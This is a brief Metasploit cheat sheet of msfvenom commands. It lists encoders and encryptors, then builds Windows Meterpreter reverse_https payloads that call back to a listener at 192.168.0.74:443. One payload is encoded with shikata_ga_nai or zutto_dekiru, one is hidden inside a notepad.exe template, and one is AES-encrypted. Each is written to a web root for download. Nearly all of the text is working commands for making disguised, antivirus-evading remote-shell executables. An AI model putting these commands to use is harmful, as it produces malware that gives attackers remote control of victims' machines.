# Metasploit

List all available encoder and encryptor in Metasploit

```bash
msfvenom --list encoder
```

```bash
msfvenom --list encrypt
```

## Encoders

```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 EXITFUNC=thread -e x86/shikata_ga_nai -f exe -o mat.exe
```

### -x option to specify a different template

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 -e x64/zutto_dekiru -x /home/kali/notepad.exe -f exe - o /var/www/html/met64_notepad.exe
```

## Encryptor&#x20;

```bash
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 --encrypt aes256 --encrypt-key fdgdgj93jf43uj983uf498f43 -f exe -o /var/www/html/met64_aes.exe
```
